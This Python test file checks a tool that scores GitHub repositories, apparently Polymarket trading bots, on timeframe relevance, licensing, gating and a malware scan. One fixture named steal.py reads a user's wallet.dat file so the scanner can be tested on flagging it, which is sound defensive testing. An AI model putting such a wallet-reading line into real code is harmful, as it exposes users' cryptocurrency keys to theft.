def test_timeframe_relevance_ignores_generic_candle_intervals():
    generic = record(description="Exchange library", readme="Fetch OHLCV with timeframe='5m' or 15m candles.",
                     source_files={"examples/ohlcv-convert-5m-to-15m.py": "tf = '5m'\n"}, manifests={}, config_templates={})
    generic["tree"] = [{"path": "examples/ohlcv-convert-5m-to-15m.py", "size": 10, "sha": "s"}]
    assert evaluate.timeframe_relevance(generic, "5m")["value"] == 0.0
    assert evaluate.timeframe_relevance(record(), "5m")["value"] == 1.0            # 代码和测试里都有 btc-updown-5m
    assert evaluate.timeframe_relevance(record(), "15m")["timeframe"]["level"] == "none"


def test_focus_repositories_are_evaluated_even_when_gated(make_http, tmp_path):
    """用户点名的仓库不论排名和门槛都做深评；报告里写明门槛，结论是不推荐。"""
    good = record()
    stale = record(requested="Old/Name", full_name="new/name", renamed_from="Old/Name", pushed_at="2024-07-01T00:00:00Z",
                   html_url="https://github.com/new/name")
    gone = {"requested": "gone/repo", "full_name": "gone/repo", "status": "not_found", "level": "meta",
            "category": "strategy", "sources": ["seed"]}
    records = [good, stale, gone]
    result = report.evaluate_all(records, REQS, CFG, ROUTES, None, timeframe="5m", now=NOW,
                                 focus=["old/name", "gone/repo", "not/listed"])
    assert result["key"]["strategy"] == ["good/bot", "Old/Name"] and result["focus_added"] == ["Old/Name"]
    g = result["g"]["Old/Name"]
    assert g["review"]["decision"].startswith("不推荐（硬性门槛：主分支超过 365 天没有更新") and not g["recommend"]
    out = report.write_reports(tmp_path, records, result, CFG)
    g03 = out["G-03"].read_text(encoding="utf-8")
    assert "另按用户点名加入 1 个" in g03 and "gone/repo：已返回 404，无法评估" in g03 and "not/listed：不在候选清单里" in g03
    assert (tmp_path / "github" / "projects" / "new__name.md").is_file()


def test_attribute_access_is_not_mistaken_for_a_wallet_file():
    rec = record(source_files={"gateway.py": "self._data_host = cfg.wallet.data_api_host\nstore = my_keystore_helper\n"},
                 manifests={}, config_templates={}, readme="")
    assert risk.malware_scan(rec, [], {"malicious": [], "vulns": []}, CFG, evaluate.repo_link)["verdict"] == "clean"
    rec["source_files"]["steal.py"] = "data = open(home + '/wallet.dat').read()\n"
    assert risk.malware_scan(rec, [], {"malicious": [], "vulns": []}, CFG, evaluate.repo_link)["verdict"] == "review"


def test_copyleft_license_can_only_be_conditionally_recommended():
    osv = {"malicious": [], "vulns": [], "checked": 3}
    mit = record()
    f = evaluate.stage_f(mit, REQS, CFG, NOW)
    assert evaluate.stage_g(mit, f, REQS, CFG, ROUTES, osv, [], "5m", None, NOW)["review"]["decision"] == "推荐"
    gpl = record(license_spdx="GPL-3.0")
    f = evaluate.stage_f(gpl, REQS, CFG, NOW)
    g = evaluate.stage_g(gpl, f, REQS, CFG, ROUTES, osv, [], "5m", None, NOW)
    assert g["review"]["decision"] == "有条件推荐" and next(r for r in g["rules"] if r["rule"] == "R-01")["result"] == "conditional"


def test_risk_control_rule_does_not_apply_to_data_projects():
    data = record(category="data")
    f = evaluate.stage_f(data, REQS, CFG, NOW)
    g = evaluate.stage_g(data, f, REQS, CFG, ROUTES, {"malicious": [], "vulns": [], "checked": 3}, [], "5m", None, NOW)
    r06 = next(r for r in g["rules"] if r["rule"] == "R-06")
    assert r06["result"] == "pass" and "不适用" in r06["detail"]


def test_key_module_gate_only_removes_repositories_that_never_mention_polymarket():
    """README 里讲 Polymarket、但没有用到常见 SDK 名称的项目（例如依赖自家框架的机器人）不能被门槛误杀。"""
    framework_bot = record(description="Polymarket open source trading bot", topics=[],
                           readme="# Bot\n\nA free Polymarket trading robot.\n", source_files={},
                           manifests={"requirements.txt": "SomeFramework[full]==2.1.1\n"}, config_templates={})
    framework_bot["tree"] = [{"path": "bot/cli.py", "size": 10, "sha": "s"}]
    f = evaluate.stage_f(framework_bot, REQS, CFG, NOW)
    assert f["function"]["polymarket_api"]["strength"] == 0 and not any("缺少关键模块" in g for g in f["gates"])
    sel = evaluate.select_key([framework_bot], {"good/bot": f}, CFG, "5m")
    assert sel["on_topic"] == 0 and sel["filler"] == ["good/bot"]              # 没有接口证据：不算有关联，只能作为补足
